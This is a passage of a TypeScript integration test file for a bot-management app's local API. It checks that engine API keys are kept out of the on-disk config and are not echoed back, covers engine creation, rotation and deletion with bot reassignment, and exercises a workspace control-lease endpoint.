    const savedKey = await api("PUT", "/api/config", { openaiCompat: { key: "SECRET-SHARED-OPENAI-COMPAT-KEY" } });
    expect(savedKey.status).toBe(200);
    try {
      const created = await api("POST", "/api/instances", {
        name: "No Key Engine",
        endpoint: "http://localhost:11495/v1",
        models: ["no-key-model"],
      });
      expect(created.status).toBe(201);
      const instanceId = created.body.instanceId;
      try {
        const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
        const persistedInstances = onDisk.instances ?? {};
        expect(Object.keys(persistedInstances)).toContain(instanceId);
        for (const entry of Object.values<any>(persistedInstances)) {
          const envJson = JSON.stringify(entry?.environment ?? {});
          expect(envJson.includes("SECRET-SHARED-OPENAI-COMPAT-KEY")).toBe(false);
        }
        expect(persistedInstances[instanceId].config?.key).toBeUndefined();
      } finally {
        await api("DELETE", `/api/instances/${instanceId}`);
      }
    } finally {
      await api("PUT", "/api/config", { openaiCompat: { key: "" } });
    }
  }, 30_000);

  it("routes a custom engine's key through PATCH ?secretStorage=external without ever persisting it to config.json", async () => {
    // The desktop shell's credential:set-instance IPC handler PATCHes this
    // route with ?secretStorage=external after encrypting the key into
    // credentials.bin — the same "never touches disk here" contract PUT
    // /api/config already gives the fixed provider secrets, now extended to
    // a dynamic per-instance key. The live instance still gets it (via
    // instanceKeyOverrides → its environment map), just never through
    // config.json.
    const created = await api("POST", "/api/instances?secretStorage=external", {
      name: "Encrypted Key Engine",
      endpoint: "http://localhost:11498/v1",
      models: ["encrypted-model"],
    });
    expect(created.status).toBe(201);
    const instanceId = created.body.instanceId;
    try {
      const patched = await api("PATCH", `/api/instances/${instanceId}?secretStorage=external`, {
        key: "sk-should-never-touch-disk",
      });
      expect(patched.status).toBe(200);

      const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      const persistedEntry = (onDisk.instances ?? {})[instanceId];
      expect(persistedEntry).toBeDefined();
      expect(JSON.stringify(persistedEntry)).not.toContain("sk-should-never-touch-disk");
      expect(persistedEntry.config?.credentialStorage).toBe("external");

      // A later cli-only PATCH (no key in the body) must not silently drop
      // the live-only override that's already in effect.
      const cliPatch = await api("PATCH", `/api/instances/${instanceId}`, { fullAuto: false });
      expect(cliPatch.status).toBe(200);
      const onDiskAfter = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(JSON.stringify((onDiskAfter.instances ?? {})[instanceId])).not.toContain("sk-should-never-touch-disk");
      expect((onDiskAfter.instances ?? {})[instanceId].config?.credentialStorage).toBe("external");

      const cleared = await api("PATCH", `/api/instances/${instanceId}?secretStorage=external`, { key: "" });
      expect(cleared.status).toBe(200);
      const onDiskCleared = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect((onDiskCleared.instances ?? {})[instanceId].config?.credentialStorage).toBeUndefined();

      const anonymous = (await api("POST", "/api/bots")).body.bot;
      try {
        expect((await api("PATCH", `/api/bots/${anonymous.id}`, {
          modelSelection: { instanceId, model: "encrypted-model" },
        })).status).toBe(200);
        expect((await api("POST", `/api/bots/${anonymous.id}/messages`, { text: "anonymous endpoint" })).status).toBe(202);
      } finally {
        await api("POST", `/api/bots/${anonymous.id}/interrupt`, { threadId: anonymous.threadId });
        await api("DELETE", `/api/bots/${anonymous.id}`);
      }
    } finally {
      await api("DELETE", `/api/instances/${instanceId}`);
    }
  }, 30_000);

  it("falls back to persisting a custom engine's key in config.json when saved without the desktop shell", async () => {
    // Dev/browser path (no Electron bridge, no ?secretStorage=external):
    // the same shape the create-time flow already uses. A later "edit key"
    // PATCH must honour that fallback exactly like the create-time POST does.
    const created = await api("POST", "/api/instances", {
      name: "Plain Key Engine",
      endpoint: "http://localhost:11499/v1",
      models: ["plain-model"],
    });
    expect(created.status).toBe(201);
    const instanceId = created.body.instanceId;
    try {
      const patched = await api("PATCH", `/api/instances/${instanceId}`, { key: "sk-plain-dev-fallback" });
      expect(patched.status).toBe(200);

      const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      const persistedEntry = (onDisk.instances ?? {})[instanceId];
      expect(persistedEntry?.config?.key).toBe("sk-plain-dev-fallback");
    } finally {
      await api("DELETE", `/api/instances/${instanceId}`);
    }
  }, 30_000);

  it("adds a second MiniMax connection with its own key and endpoint", async () => {
    // The second engine that can carry more than one instance. Everything
    // the openai-compat path already proves has to hold here too — the key
    // never lands in the persisted `environment`, the encrypted-store PATCH
    // keeps it off disk entirely — and the driver choice itself has to be
    // validated, or POST /api/instances becomes a way to mint a second
    // instance of an engine that cannot arbitrate one.
    expect((await api("POST", "/api/instances", {
      name: "Not A Driver",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "definitely-not-a-driver",
      key: "sk-refused",
    })).status).toBe(400);
    // boxAgent declares supportsMultipleInstances: false.
    expect((await api("POST", "/api/instances", {
      name: "Second Computer",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "boxAgent",
      key: "sk-refused",
    })).status).toBe(400);
    // These three DO declare supportsMultipleInstances, and every one of them
    // would be handed a workspace credential it reads from process.env or a
    // CLI login in the user's home directory. A second instance pointed at an
    // endpoint typed into this route would receive it, so the gate is
    // `supportsMultipleInstances` AND `install.apiKeyOnly`.
    for (const driver of ["grok", "piAgent", "antigravityAgent", "claudeAgent", "codex"]) {
      const refused = await api("POST", "/api/instances", {
        name: `Second ${driver}`,
        endpoint: "http://127.0.0.1:11497/v1",
        driver,
        key: "sk-refused",
      });
      expect(refused.status, driver).toBe(400);
      expect(refused.body.error, driver).toContain("can only be configured once");
    }
    // A paid hosted API still needs a key of its own: no workspace credential
    // will ever reach a non-reserved instance, so a keyless one could do
    // nothing but fail every turn.
    const keyless = await api("POST", "/api/instances", {
      name: "Keyless MiniMax",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "minimax",
    });
    expect(keyless.status).toBe(400);
    expect(keyless.body.error).toContain("API key is required");
    // A custom icon reaches the engine rail only through the live instance's
    // own `iconUrl`, which a driver has to read out of its config and expose.
    // MiniMax's config schema has exactly one field, so an icon accepted here
    // would be configuration that silently does nothing.
    const iconed = await api("POST", "/api/instances", {
      name: "Iconed MiniMax",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "minimax",
      key: "sk-refused",
      iconUrl: "https://example.test/icon.svg",
    });
    expect(iconed.status).toBe(400);
    expect(iconed.body.error).toContain("does not support a custom icon");
    // …unless the desktop shell is about to commit one to its encrypted
    // store, which is the one keyless create that is not a broken engine.
    const declared = await api("POST", "/api/instances?secretStorage=external", {
      name: "Declared MiniMax",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "minimax",
    });
    expect(declared.status).toBe(201);
    expect((await api("DELETE", `/api/instances/${declared.body.instanceId}`)).status).toBe(200);
    // openai-compat is the exception: an endpoint needing no auth at all —
    // Ollama, LM Studio, vLLM — is a first-class use, and safe because the
    // driver refuses the workspace key for a non-reserved instance.
    const anonymous = await api("POST", "/api/instances", {
      name: "Anonymous Local",
      endpoint: "http://127.0.0.1:11494/v1",
      models: ["local-model"],
    });
    expect(anonymous.status).toBe(201);
    expect(
      JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"))
        .instances[anonymous.body.instanceId].config.credentialStorage,
    ).toBeUndefined();
    expect((await api("DELETE", `/api/instances/${anonymous.body.instanceId}`)).status).toBe(200);

    const created = await api("POST", "/api/instances", {
      name: "MiniMax China",
      endpoint: "http://127.0.0.1:11497/v1",
      driver: "minimax",
      key: "sk-minimax-second-instance",
    });
    expect(created.status).toBe(201);
    const instanceId = created.body.instanceId;
    expect(instanceId).toContain("custom-minimax-china");
    try {
      const found = (await api("GET", "/api/instances")).body.instances
        .find((i: any) => i.instanceId === instanceId);
      expect(found).toBeDefined();
      expect(found.driverKind).toBe("minimax");
      expect(found.displayName).toBe("MiniMax China");
      // The reserved `minimax` instance is not custom; this one is, which is
      // what puts a Delete button on its row.
      expect(found.isCustom).toBe(true);
      expect((await api("GET", "/api/instances")).body.instances
        .find((i: any) => i.instanceId === "minimax").isCustom).toBe(false);
      // MiniMax ships its own catalog — a second connection offers the same
      // models without anybody retyping them.
      expect(found.models.options.length).toBeGreaterThan(0);

      const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      const entry = (onDisk.instances ?? {})[instanceId];
      expect(entry.driver).toBe("minimax");
      expect(entry.config.url).toBe("http://127.0.0.1:11497/v1");
      // Dev/browser fallback shape, exactly as openai-compat stores it.
      expect(entry.config.key).toBe("sk-minimax-second-instance");
      // …and never a second copy in the persisted environment: that copy is
      // injected for the live driver and stripped again on the way to disk,
      // so a rotated key can never leave a stale one behind.
      expect(entry.environment?.MINIMAX_API_KEY).toBeUndefined();
      for (const persisted of Object.values<any>(onDisk.instances ?? {})) {
        expect(JSON.stringify(persisted?.environment ?? {})).not.toContain("sk-minimax-second-instance");
      }

      // Rotating it leaves exactly one copy behind, in config.
      expect((await api("PATCH", `/api/instances/${instanceId}`, { key: "sk-minimax-rotated" })).status).toBe(200);
      const rotated = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(JSON.stringify(rotated.instances ?? {})).not.toContain("sk-minimax-second-instance");
      expect((rotated.instances ?? {})[instanceId].config.key).toBe("sk-minimax-rotated");
      expect((rotated.instances ?? {})[instanceId].environment?.MINIMAX_API_KEY).toBeUndefined();

      // A bot can be pointed at it by instance id like any other engine.
      const bot = (await api("POST", "/api/bots", {
        name: "China Bot",
        modelSelection: { instanceId, model: "MiniMax-M3" },
      })).body.bot;
      try {
        expect(bot.modelSelection.instanceId).toBe(instanceId);
      } finally {
        await api("DELETE", `/api/bots/${bot.id}`);
      }
    } finally {
      expect((await api("DELETE", `/api/instances/${instanceId}`)).status).toBe(200);
    }
    expect((await api("GET", "/api/instances")).body.instances
      .find((i: any) => i.instanceId === instanceId)).toBeUndefined();
    // The default connection is still protected from deletion.
    expect((await api("DELETE", "/api/instances/minimax")).status).toBe(400);
  }, 60_000);

  it("reports the two API-key engines' state and endpoint on /api/config, and saves them", async () => {
    // Before this, `configStatus()` hand-listed every section and had no
    // entry for either engine that is configured with an endpoint and a key
    // instead of a CLI login — so the API Keys panel had no way to show
    // whether a key was saved, and no way to save one.
    const boot = (await api("GET", "/api/config")).body;
    expect(boot.minimax).toEqual({ configured: false, url: "", pending: false });
    expect(boot.openaiCompat).toEqual({ configured: false, url: "", pending: false });

    try {
      const saved = await api("PUT", "/api/config", {
        minimax: { key: "sentinel-workspace-minimax-key", url: "https://api.minimaxi.com/v1" },
      });
      expect(saved.status).toBe(200);
      const after = (await api("GET", "/api/config")).body;
      // The key is reported as a boolean and never echoed; the endpoint is
      // configuration, so it comes back in full.
      expect(after.minimax).toEqual({ configured: true, url: "https://api.minimaxi.com/v1", pending: false });
      expect(JSON.stringify(after)).not.toContain("sentinel-workspace-minimax-key");

      // …and it reaches the reserved instance, which is the whole point.
      const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(onDisk.minimax.url).toBe("https://api.minimaxi.com/v1");
      expect(onDisk.minimax.key).toBe("sentinel-workspace-minimax-key");
      // Never copied into any instance's persisted environment.
      for (const entry of Object.values<any>(onDisk.instances ?? {})) {
        expect(JSON.stringify(entry?.environment ?? {})).not.toContain("sentinel-workspace-minimax-key");
      }

      // The desktop path: the key goes to the encrypted store, and this
      // route persists only the tombstone plus the durable marker.
      const external = await api("PUT", "/api/config?secretStorage=external", {
        minimax: { key: "sentinel-encrypted-minimax-key" },
      });
      expect(external.status).toBe(200);
      const externalDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(JSON.stringify(externalDisk.minimax)).not.toContain("sentinel-encrypted-minimax-key");
      expect(externalDisk.minimax.credentialStorage).toBe("external");
      expect(externalDisk.minimax.key).toBe("");
      // The endpoint saved a moment ago survives the credential-only save.
      expect(externalDisk.minimax.url).toBe("https://api.minimaxi.com/v1");
      // The key stays LIVE in this process — the desktop shell committed it
      // to the encrypted store and `syncCredentialEnv` keeps the running
      // harness in step, exactly as it does for every other credential on
      // this path. The tombstone and the marker just asserted are what make
      // `pending` true on the NEXT launch, before the shell replays the
      // store; `engineKeyStatus` in src/lib/engine-key-config.test.ts covers
      // how the panel renders that state.
      expect((await api("GET", "/api/config")).body.minimax).toEqual({
        configured: true,
        url: "https://api.minimaxi.com/v1",
        pending: false,
      });

      // Clearing drops the marker, so an anonymous endpoint stays valid.
      expect((await api("PUT", "/api/config?secretStorage=external", { minimax: { key: "" } })).status).toBe(200);
      const cleared = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(cleared.minimax.credentialStorage).toBeUndefined();
      expect((await api("GET", "/api/config")).body.minimax.pending).toBe(false);

      // `credentialStorage` is the store's to write, never the caller's.
      expect((await api("PUT", "/api/config", {
        minimax: { credentialStorage: "external" },
      })).status).toBe(400);
    } finally {
      await api("PUT", "/api/config", { minimax: { key: "", url: "" } });
    }
    expect((await api("GET", "/api/config")).body.minimax).toEqual({
      configured: false,
      url: "",
      pending: false,
    });
  }, 30_000);

  it("routes a MiniMax connection's key through the same encrypted store openai-compat uses", async () => {
    // The desktop shell creates the instance without a key (the bridge holds
    // it) and then PATCHes ?secretStorage=external. Nothing about that path
    // was openai-compat-specific except the driver check it used to make.
    const created = await api("POST", "/api/instances?secretStorage=external", {
      name: "MiniMax Gateway",
      endpoint: "http://127.0.0.1:11496/v1",
      driver: "minimax",
    });
    expect(created.status).toBe(201);
    // Marked at CREATE time, not by the follow-up PATCH: otherwise there is a
    // window in which the instance exists keyless AND unmarked, which is the
    // one state that reads as an intentionally anonymous engine.
    expect(
      JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"))
        .instances[created.body.instanceId].config.credentialStorage,
    ).toBe("external");
    const instanceId = created.body.instanceId;
    try {
      expect((await api("PATCH", `/api/instances/${instanceId}?secretStorage=external`, {
        key: "sk-minimax-never-touches-disk",
      })).status).toBe(200);

      const onDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      const entry = (onDisk.instances ?? {})[instanceId];
      expect(JSON.stringify(entry)).not.toContain("sk-minimax-never-touches-disk");
      expect(entry.config.credentialStorage).toBe("external");
      expect(entry.config.key).toBeUndefined();
      expect(entry.environment?.MINIMAX_API_KEY).toBeUndefined();

      // An unrelated PATCH must not drop the live-only override.
      expect((await api("PATCH", `/api/instances/${instanceId}`, { fullAuto: false })).status).toBe(200);
      const after = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(JSON.stringify((after.instances ?? {})[instanceId])).not.toContain("sk-minimax-never-touches-disk");
      expect((after.instances ?? {})[instanceId].config.credentialStorage).toBe("external");

      expect((await api("PATCH", `/api/instances/${instanceId}?secretStorage=external`, { key: "" })).status).toBe(200);
      const cleared = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect((cleared.instances ?? {})[instanceId].config.credentialStorage).toBeUndefined();
    } finally {
      expect((await api("DELETE", `/api/instances/${instanceId}`)).status).toBe(200);
    }
  }, 30_000);

  it("keeps a custom engine's live-only encrypted key across an unrelated global provider reload", async () => {
    // PATCH /api/instances/:id?secretStorage=external sets an in-memory-only
    // instanceKeyOverrides entry, applied by that one route to the live
    // registry entry it just reloaded. reloadProviders() — triggered by ANY
    // unrelated settings change (a different provider's own credential, bot
    // defaults, …) — rebuilds the WHOLE fleet from instanceConfigs(cfg)
    // alone; without withInstanceKeyOverrides() this silently dropped every
    // encrypted custom-engine key until the app restarted and Electron
    // replayed it. Prove it end-to-end: a real turn against a real fixture
    // endpoint, sent only after a real global reload, still carries the key.
    let capturedAuthorization: string | null | undefined;
    const fixture = createServer((req, res) => {
      if (req.method === "POST" && req.url?.includes("/chat/completions")) {
        capturedAuthorization = req.headers.authorization ?? null;
        res.writeHead(200, { "content-type": "text/event-stream" });
        res.end('data: {"choices":[{"delta":{"content":"ok"}}]}\n' + "data: [DONE]\n");
        return;
      }
      res.writeHead(404);
      res.end();
    });
    await new Promise<void>((resolve) => fixture.listen(0, "127.0.0.1", resolve));
    const port = (fixture.address() as { port: number }).port;

    const created = await api("POST", "/api/instances", {
      name: "Reload Survives Engine",
      endpoint: `http://127.0.0.1:${port}/v1`,
      models: ["reload-test-model"],
    });
    expect(created.status).toBe(201);
    const instanceId = created.body.instanceId;

    try {
      const patched = await api("PATCH", `/api/instances/${instanceId}?secretStorage=external`, {
        key: "sk-reload-survives",
      });
      expect(patched.status).toBe(200);

      // An unrelated provider credential is a documented reloadProviders()
      // trigger (PUT /api/config's own reloadKeys check) — "xai" is not in
      // that route's no-reload exclusion list (profile/tts/imageGen/vps/…).
      const unrelatedSave = await api("PUT", "/api/config", { xai: { key: "unrelated-xai-key-for-reload-trigger" } });
      expect(unrelatedSave.status).toBe(200);

      const botRes = await api("POST", "/api/bots", {
        name: "Reload Survives Bot",
        modelSelection: { instanceId, model: "reload-test-model" },
      });
      expect(botRes.status).toBe(201);
      const botId = botRes.body.bot.id;
      try {
        const sent = await api("POST", `/api/bots/${botId}/messages`, { text: "does the key survive?" });
        expect(sent.status).toBe(202);

        await expect
          .poll(async () => {
            const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
              (candidate: { id: string }) => candidate.id === botId,
            );
            return state?.busy;
          }, { timeout: 10_000 })
          .toBe(false);

        expect(capturedAuthorization).toBe("Bearer sk-reload-survives");
      } finally {
        await api("DELETE", `/api/bots/${botId}`);
      }
    } finally {
      await api("PUT", "/api/config", { xai: { key: "" } });
      await api("DELETE", `/api/instances/${instanceId}`);
      await new Promise<void>((resolve) => fixture.close(() => resolve()));
    }
  }, 30_000);

  it("does not interrupt an unrelated busy bot when adding a new custom engine", async () => {
    // Adding an independent engine used to call the global reloadProviders(),
    // which disposes EVERY provider and settles every busy bot as
    // interrupted — even bots that never touch the new engine.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((i: any) => i.instanceId === "claude");
    const bot = (await api("POST", "/api/bots", { name: "Busy During Add", computers: [] })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
        computers: [],
      })).status).toBe(200);
      // the fixture CLI hangs, so this turn stays live until it is stopped
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hang forever" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);

      const created = await api("POST", "/api/instances", {
        name: "Unrelated Engine",
        endpoint: "http://localhost:11494/v1",
        models: ["unrelated-model"],
      });
      expect(created.status).toBe(201);
      const newInstanceId = created.body.instanceId;
      try {
        // give any (incorrect) global teardown a moment to have taken effect
        await new Promise((resolve) => setTimeout(resolve, 250));
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        expect(state?.busy).toBe(true);
      } finally {
        await api("DELETE", `/api/instances/${newInstanceId}`);
      }
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 60_000);

  it("excludes the deleted engine from replacement selection, picking a real other engine instead of itself", async () => {
    // Disable every other fixture engine and add a SECOND custom engine
    // besides the one being deleted, so a real (non-empty) replacement
    // exists — the exact condition that exposed the original bug:
    // defaultSelection() still sees the instance being deleted in the live
    // registry (deletion hasn't happened yet) and would hand back the
    // about-to-be-deleted instance's own id as "the replacement", leaving
    // the bot's next turn pointed at nothing.
    const toDisable = ["claude", "claude2", "crasher"];
    for (const id of toDisable) {
      expect((await api("PATCH", `/api/instances/${id}`, { enabled: false })).status).toBe(200);
    }
    let backupId = "";
    try {
      const backup = await api("POST", "/api/instances", {
        name: "Backup Engine",
        endpoint: "http://localhost:11496/v1",
        models: ["backup-model"],
      });
      expect(backup.status).toBe(201);
      backupId = backup.body.instanceId;

      const created = await api("POST", "/api/instances", {
        name: "Solo Engine",
        endpoint: "http://localhost:11493/v1",
        models: ["solo-model"],
      });
      expect(created.status).toBe(201);
      const instanceId = created.body.instanceId;

      const botRes = await api("POST", "/api/bots", {
        name: "Solo Bot",
        modelSelection: { instanceId, model: "solo-model" },
      });
      expect(botRes.status).toBe(201);
      const soloBotId = botRes.body.bot.id;

      const deleted = await api("DELETE", `/api/instances/${instanceId}`);
      expect(deleted.status).toBe(200);

      const botsAfter = await api("GET", "/api/bots");
      const foundBot = botsAfter.body.bots.find((b: any) => b.id === soloBotId);
      expect(foundBot).toBeDefined();
      // A real replacement — not itself, and not the empty string
      // defaultSelection() honestly reports when nothing else is available
      // (see "refuses to delete an engine when no replacement is available"
      // below for that case).
      expect(foundBot.modelSelection.instanceId).not.toBe(instanceId);
      expect(foundBot.modelSelection.instanceId).not.toBe("");

      await api("DELETE", `/api/bots/${soloBotId}`);
    } finally {
      if (backupId) await api("DELETE", `/api/instances/${backupId}`);
      for (const id of toDisable) {
        expect((await api("PATCH", `/api/instances/${id}`, { enabled: true })).status).toBe(200);
      }
      const restored = await api("GET", "/api/instances?fresh=1");
      for (const id of toDisable) {
        const row = restored.body.instances.find((i: any) => i.instanceId === id);
        expect(row?.enabled).toBe(true);
      }
    }
  }, 60_000);

  it("refuses to delete an engine when no other engine is available to reassign its bots", async () => {
    // With every other fixture engine disabled, the about-to-be-deleted
    // custom engine is the ONLY available instance, so excluding it from
    // the replacement pool leaves defaultSelection() with nothing —
    // deliberately an empty {instanceId:"", model:""}, the honest answer
    // for a bot being freshly created. Silently writing that into an
    // EXISTING bot used to leave it referencing instanceId "", failing
    // every future turn with no way back short of manual reconfiguration.
    // Deletion must be refused instead, the same way a busy affected bot
    // already is.
    const instancesRes = await api("GET", "/api/instances");
    const toDisable = (instancesRes.body.instances as Array<{ instanceId: string; enabled: boolean }>)
      .filter((i) => i.enabled)
      .map((i) => i.instanceId);
    for (const id of toDisable) {
      expect((await api("PATCH", `/api/instances/${id}`, { enabled: false })).status).toBe(200);
    }
    try {
      const created = await api("POST", "/api/instances", {
        name: "Only Engine",
        endpoint: "http://localhost:11497/v1",
        models: ["only-model"],
      });
      expect(created.status).toBe(201);
      const instanceId = created.body.instanceId;

      const botRes = await api("POST", "/api/bots", {
        name: "Only Bot",
        modelSelection: { instanceId, model: "only-model" },
      });
      expect(botRes.status).toBe(201);
      const onlyBotId = botRes.body.bot.id;

      try {
        const deleted = await api("DELETE", `/api/instances/${instanceId}`);
        expect(deleted.status).toBe(409);
        expect(deleted.body.error).toMatch(/no other configured engine is available/);

        // Nothing changed: the bot still references the engine, and the
        // engine itself is still there.
        const botsAfter = await api("GET", "/api/bots");
        const foundBot = botsAfter.body.bots.find((b: any) => b.id === onlyBotId);
        expect(foundBot?.modelSelection.instanceId).toBe(instanceId);
        const instancesAfter = await api("GET", "/api/instances");
        expect(instancesAfter.body.instances.some((i: any) => i.instanceId === instanceId)).toBe(true);
      } finally {
        await api("DELETE", `/api/bots/${onlyBotId}`);
        await api("DELETE", `/api/instances/${instanceId}`);
      }
    } finally {
      for (const id of toDisable) {
        expect((await api("PATCH", `/api/instances/${id}`, { enabled: true })).status).toBe(200);
      }
      const restored = await api("GET", "/api/instances?fresh=1");
      for (const id of toDisable) {
        const row = restored.body.instances.find((i: any) => i.instanceId === id);
        expect(row?.enabled).toBe(true);
      }
    }
  }, 60_000);

  it("does not interrupt an unrelated busy bot when deleting an unused custom engine", async () => {
    // Deleting a custom engine used to call the global reloadProviders(),
    // which disposes EVERY provider and settles every busy bot as
    // interrupted — even one on `claude` that never referenced the engine
    // being deleted. The affectedBots guard already permits this deletion
    // (the busy bot doesn't reference it); only the deleted instance's own
    // registry entry and bus attachment may go away.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((i: any) => i.instanceId === "claude");
    const created = await api("POST", "/api/instances", {
      name: "Unrelated Delete Engine",
      endpoint: "http://localhost:11491/v1",
      models: ["unrelated-delete-model"],
    });
    expect(created.status).toBe(201);
    const newInstanceId = created.body.instanceId;

    const bot = (await api("POST", "/api/bots", { name: "Busy During Delete", computers: [] })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
        computers: [],
      })).status).toBe(200);
      // the fixture CLI hangs, so this turn stays live until it is stopped
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hang forever" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);

      const deleted = await api("DELETE", `/api/instances/${newInstanceId}`);
      expect(deleted.status).toBe(200);

      const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(state?.busy).toBe(true);

      const instancesAfter = (await api("GET", "/api/instances")).body.instances;
      expect(instancesAfter.some((i: any) => i.instanceId === newInstanceId)).toBe(false);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 30_000);

  it("rewrites a task-level model override that references a deleted engine, not just the bot's own selection", async () => {
    // A bot can use a deleted engine through a task-level modelSelection
    // override while its own top-level modelSelection points elsewhere —
    // sendBotTurn prioritizes the task override, so a stale one surviving
    // deletion would still fail on the next turn even though the bot
    // "looks" reassigned.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((i: any) => i.instanceId === "claude");

    const created = await api("POST", "/api/instances", {
      name: "Task Override Engine",
      endpoint: "http://localhost:11492/v1",
      models: ["task-model"],
    });
    expect(created.status).toBe(201);
    const instanceId = created.body.instanceId;

    const botRes = await api("POST", "/api/bots", {
      name: "Task Override Bot",
      modelSelection: { instanceId: "claude", model: claude.models.default },
      computers: [],
    });
    expect(botRes.status).toBe(201);
    const botId = botRes.body.bot.id;

    try {
      const taskRes = await api("POST", `/api/bots/${botId}/tasks`, { title: "Side task" });
      expect(taskRes.status).toBe(201);
      const threadId = taskRes.body.task.threadId;

      const setSelection = await api("PATCH", `/api/bots/${botId}/tasks/${threadId}`, {
        modelSelection: { instanceId, model: "task-model" },
      });
      expect(setSelection.status).toBe(200);
      expect(setSelection.body.task.modelSelection.instanceId).toBe(instanceId);

      const deleted = await api("DELETE", `/api/instances/${instanceId}`);
      expect(deleted.status).toBe(200);

      const after = await api("GET", "/api/bots");
      const freshBot = after.body.bots.find((b: any) => b.id === botId);
      expect(freshBot).toBeDefined();
      // the bot's own selection never referenced the deleted engine
      expect(freshBot.modelSelection.instanceId).toBe("claude");
      // but the task-level override must no longer reference it either
      const freshTask = freshBot.tasks.find((t: any) => t.threadId === threadId);
      expect(freshTask).toBeDefined();
      expect(freshTask.modelSelection?.instanceId).not.toBe(instanceId);
    } finally {
      await api("DELETE", `/api/bots/${botId}`);
    }
  }, 30_000);
});

describe("computer control API (who is driving)", () => {
  let botId = "";

  beforeAll(async () => {
    const created = await api("POST", "/api/bots", {});
    botId = created.body.bot.id;
  });

  it("starts disengaged", async () => {
    const res = await api("GET", `/api/bots/${botId}/computer/control`);
    expect(res.status).toBe(200);
    expect(res.body).toEqual({ held: false, helpReason: null, heldSinceMs: null });
  });

  it("take → held, broadcast on the wire, release → disengaged", async () => {
    const sse = await openSse(`${BASE}/api/events`);
    try {
      const took = await api("POST", `/api/bots/${botId}/computer/control`, { action: "take" });
      expect(took.status).toBe(200);
      expect(took.body.held).toBe(true);
      const frame = await sse.until(
        (f) => f.kind === "computer-control" && f.botId === botId && f.held === true,
      );
      expect(frame.helpReason).toBeNull();
      const hydrated = await api("GET", "/api/bots");
      expect(hydrated.body.computerControl[botId]).toEqual({ held: true, helpReason: null });
      const released = await api("POST", `/api/bots/${botId}/computer/control`, { action: "release" });
      expect(released.body.held).toBe(false);
    } finally {
      sse.close();
    }
  });

  it("atomically owns and conditionally releases a workspace lease without returning its id", async () => {
    const owner = "lease_5b6bbbd2-b88b-4c50-a748-ec87f332662f";
    const other = "lease_ed602995-306f-480a-8817-e8d8c8fe7d90";
    const took = await api("POST", `/api/bots/${botId}/computer/control`, {
      action: "take",
      controlLeaseId: owner,
    });
    expect(took.body).toMatchObject({ held: true, owned: true, acquired: true });
    expect(JSON.stringify(took.body)).not.toContain(owner);

    const blocked = await api("POST", `/api/bots/${botId}/computer/control`, {
      action: "take",
      controlLeaseId: other,
    });
    expect(blocked.body).toMatchObject({ held: true, owned: false, acquired: false });

    const wrongRelease = await api("POST", `/api/bots/${botId}/computer/control`, {
      action: "release",
      controlLeaseId: other,
    });
    expect(wrongRelease.body).toMatchObject({ held: true, released: false });

    const released = await api("POST", `/api/bots/${botId}/computer/control`, {
      action: "release",
      controlLeaseId: owner,
    });
    expect(released.body).toMatchObject({ held: false, released: true });
    expect(JSON.stringify(released.body)).not.toContain(owner);
  });

  it("rejects malformed workspace leases without echoing them", async () => {
    const invalid = "bad lease value";
    const res = await api("POST", `/api/bots/${botId}/computer/control`, {
      action: "take",
      controlLeaseId: invalid,
    });
    expect(res.status).toBe(400);
    expect(JSON.stringify(res.body)).not.toContain(invalid);
  });

  it("refuses an unknown action and an unknown bot", async () => {
    const bad = await api("POST", `/api/bots/${botId}/computer/control`, { action: "hijack" });
    expect(bad.status).toBe(400);
    const ghost = await api("GET", "/api/bots/nope/computer/control");
    expect(ghost.status).toBe(404);
  });

  it("refuses a form-shaped POST — control mutations are JSON-only", async () => {
    const res = await fetch(`${BASE}/api/bots/${botId}/computer/control`, {
      method: "POST",
      headers: { "content-type": "application/x-www-form-urlencoded" },
